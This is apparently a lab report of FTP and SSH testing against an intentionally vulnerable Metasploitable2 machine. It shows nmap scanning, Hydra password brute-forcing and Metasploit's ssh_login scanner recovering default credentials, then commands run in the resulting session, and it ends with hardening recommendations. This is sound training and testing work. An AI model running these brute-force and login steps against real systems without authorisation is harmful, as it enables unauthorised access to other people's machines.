
# FTP and SSH Security Testing – Metasploitable2

## 1. Project Overview

This practical exercise demonstrates FTP and SSH security testing against an intentionally vulnerable Metasploitable2 virtual machine. The assessment uses Kali Linux as the testing machine and Nmap, Hydra and Metasploit Framework to identify exposed services, test authentication security and verify remote access.

The testing was conducted in an isolated virtual lab using VMware Workstation.

## 2. Lab Environment and Installation

### 2.1 Virtualisation Platform

VMware Workstation was used to create and operate two virtual machines for the practical security assessment.

### 2.2 Virtual Machine Configuration

| Virtual Machine | Operating System | Purpose |
|---|---|---|
| Machine 1 | Kali Linux | Attacker machine used to perform security testing. |
| Machine 2 | Metasploitable2 | Intentionally vulnerable target machine. |

### 2.3 Installation Instructions

**Step 1: Install VMware Workstation**

Install VMware Workstation on the host computer to provide the virtualisation environment required to operate both virtual machines.

**Step 2: Install Kali Linux**

Create a new virtual machine in VMware Workstation and install Kali Linux using its installation ISO image. Complete the operating system configuration and boot into the Kali Linux desktop.

**Step 3: Install Metasploitable2**

Download the Metasploitable2 virtual machine image, extract the downloaded archive and open its existing virtual machine configuration in VMware Workstation. Start the virtual machine to boot into the vulnerable operating system.

**Step 4: Configure Virtual Networking**

Configure both virtual machines to communicate through the same VMware virtual network. This allows Kali Linux to reach Metasploitable2 for the security testing activities.

### 2.4 Network Configuration

| Configuration | Details |
|---|---|
| Attacker machine | Kali Linux |
| Target machine | Metasploitable2 |
| Target IP address | `192.168.182.144` |
| Virtualisation platform | VMware Workstation |

The target IP address was identified during network discovery and used throughout the practical testing activities.

## 3. Execution Instructions

### 3.1 Start the Virtual Machines

Start both Kali Linux and Metasploitable2 from VMware Workstation.

Ensure that both machines are running and connected to the configured virtual network before beginning the assessment.

### 3.2 Prepare the Testing Environment

The following tools were used during the assessment:

| Tool | Purpose |
|---|---|
| Nmap | Network scanning and service identification. |
| Hydra | FTP and SSH authentication testing. |
| Metasploit Framework | SSH login testing and remote session establishment. |
| FTP client | Verification of FTP authentication. |

Two dictionary files, `users.txt` and `passwords.txt`, were prepared in Kali Linux for authentication testing.

## 4. Testing Procedures

### 4.1 Network Scanning Using Nmap

**Command:**

```bash
nmap -sV 192.168.182.144
```

**Explanation:**

The command scans the target machine to identify open TCP ports and detect running services, including their software names and versions.

**Key observations:**

- Target IP: `192.168.182.144`
- FTP: `vsftpd 2.3.4` (Port 21)
- SSH: `OpenSSH 4.7p1` (Port 22)
- Telnet: Port 23
- HTTP: Apache 2.2.8 (Port 80)
- MySQL: Port 3306
- Multiple additional services were identified.

### 4.2 FTP Brute-Force Testing Using Hydra

**Command:**

```bash
hydra -L users.txt -P passwords.txt ftp://192.168.182.144
```

**Explanation:**

The command performs FTP password testing using usernames from `users.txt` and passwords from `passwords.txt` to identify valid login credentials.

**Result:**

```text
[21][ftp] host: 192.168.182.144
login: msfadmin
password: msfadmin

1 valid password found
```

The testing successfully identified the FTP credentials `msfadmin:msfadmin`.

### 4.3 Connecting to the FTP Service

**Command:**

```bash
ftp 192.168.182.144
```

**Explanation:**

The command establishes an FTP connection with the target machine, allowing the tester to authenticate and interact with its accessible files.

**Authentication:**

```text
Name: msfadmin
Password: msfadmin
```

**Result:**

```text
230 Login successful.
```

The response confirms successful FTP authentication using the previously discovered credentials.

**Exit command:**

```bash
exit
```

Terminates the active FTP connection and returns to the Kali Linux terminal.

### 4.4 SSH Brute-Force Testing Using Hydra

**Command:**

```bash
hydra -L users.txt -P passwords.txt ssh://192.168.182.144
```

**Explanation:**

The command attempts SSH authentication using combinations of usernames and passwords, but fails because the server supports incompatible legacy MAC algorithms.

**Error encountered:**

```text
kex error: no match for method mac algo
```

**Reason for failure:**

The older OpenSSH server supports MAC algorithms that the modern Hydra SSH client does not offer by default, preventing successful key exchange.

### 4.5 SSH Authentication Testing Using Metasploit

#### Step 1: Launching Metasploit Framework

**Command:**

```bash
msfconsole
```

**Explanation:**

The Metasploit Framework was launched to provide an interactive environment for conducting SSH authentication testing using its available auxiliary modules.

#### Step 2: Selecting the SSH Login Scanner

**Command:**

```bash
use auxiliary/scanner/ssh/ssh_login
```

Loads the SSH login scanner module to test supplied username and password combinations against the target's SSH service.

#### Step 3: Configuring the Target IP Address

**Command:**

```bash
set RHOSTS 192.168.182.144
```

Specifies the target machine's IP address for the SSH authentication testing operation.

#### Step 4: Configuring the SSH Port

**Command:**

```bash
set RPORT 22
```

Sets the remote SSH service port to 22, identifying the port used by the target machine for SSH connections.

#### Step 5: Providing the Username Dictionary

**Command:**

```bash
set USER_FILE users.txt
```

Specifies the username dictionary containing possible account names for the SSH authentication testing process.

#### Step 6: Providing the Password Dictionary

**Command:**

```bash
set PASS_FILE passwords.txt
```

Specifies the password dictionary containing potential passwords that the scanner will test against the supplied usernames.

#### Step 7: Executing the SSH Scanner

**Command:**

```bash
run
```

Executes the configured SSH scanner, testing username and password combinations to identify valid credentials and establish an authenticated session.

**Successful result:**

```text
[+] 192.168.182.144:22 - Success:
'msfadmin:msfadmin'

[*] SSH session 1 opened
```

The scanner successfully identified the credentials `msfadmin:msfadmin` and established an SSH session with the target machine.

### 4.6 Interacting with the Established SSH Session

#### Opening the SSH Session

**Command:**

```bash
sessions -i 1
```

Interacts with session number 1, providing an interactive SSH connection through which commands can be executed remotely.

#### Listing Directory Contents

**Command:**

```bash
ls -lr
```

Displays directory contents in long format and reverse order, providing information about accessible files and directories.

**Observed output:**

```text
drwxr-xr-x 6 msfadmin msfadmin 4096 2010-04-27 23:44 vulnerable
```

#### Identifying the Current Working Directory

**Command:**

```bash
pwd
```

Displays the current working directory on the remote machine, confirming that the authenticated session operates within `/home/msfadmin`.

**Observed output:**

```text
/home/msfadmin
```

#### Identifying User Account and Privileges

**Command:**

```bash
id
```

Displays the authenticated user's numerical identity, group memberships and associated privileges, helping determine the level of access obtained.

**Observed output:**

```text
uid=1000(msfadmin) gid=1000(msfadmin) groups=...
```

The output confirms that the session operates under the `msfadmin` account rather than the privileged root account.

#### Listing Available Files and Directories

**Command:**

```bash
ls
```

Lists files and directories in the current working location, confirming that the authenticated user can access the vulnerable directory.

**Observed output:**

```text
vulnerable
```

## 5. Testing Results

The following table summarises the outcomes obtained during the practical security assessment.

| Testing Activity | Result |
|---|---|
| Nmap service detection | Multiple open ports and services identified. |
| FTP brute-force testing | Successful. |
| FTP authentication | Successful. |
| SSH Hydra testing | Failed due to MAC algorithm incompatibility. |
| Metasploit SSH authentication | Successful. |
| SSH session establishment | Successful. |
| Remote command execution | Successful. |
| User identification | `msfadmin`, UID 1000. |
| Root access | Not demonstrated. |

## 6. Review and Analysis

### 6.1 Identified Security Weaknesses

The testing identified weak and default credentials on the FTP and SSH services. Both services accepted the credentials `msfadmin:msfadmin`, demonstrating inadequate authentication security within the target environment.

The Nmap scan also identified several additional exposed services, including Telnet, outdated Apache, MySQL and other network services. These services represent potential security risks requiring further investigation.

### 6.2 Technical Challenges

The initial SSH authentication testing using Hydra encountered a MAC algorithm compatibility issue because the older OpenSSH server supported legacy algorithms that the modern client did not offer by default.

Metasploit's SSH login scanner was subsequently used and successfully established an authenticated session. This allowed the assessment to continue without modifying the target's SSH configuration.

### 6.3 Access Verification

The commands `ls -lr`, `pwd`, `id` and `ls` were executed within the established SSH session. Their outputs confirmed successful remote command execution, directory access and the identity of the authenticated account.

However, the session operated under the standard `msfadmin` account with UID 1000. Root-level access was not demonstrated during this testing.

### 6.4 Security Recommendations

The following security improvements are recommended:

- Replace default credentials with strong, unique passwords.
- Disable unnecessary network services and close unused ports.
- Restrict FTP access and consider replacing unencrypted FTP with secure file transfer alternatives.
- Update outdated operating systems and service software.
- Configure SSH to use secure, modern cryptographic algorithms.
- Monitor authentication attempts and investigate repeated failed logins.

## 7. Conclusion

The practical assessment demonstrated how network scanning and authentication testing can identify weaknesses in an intentionally vulnerable system. Nmap identified multiple exposed services, while Hydra successfully discovered default FTP credentials. Although the initial SSH testing encountered a compatibility issue, Metasploit successfully authenticated using the same credentials and established a remote session. Subsequent commands verified directory access and account privileges. The results highlight the importance of strong authentication, secure service configurations and regular software updates.

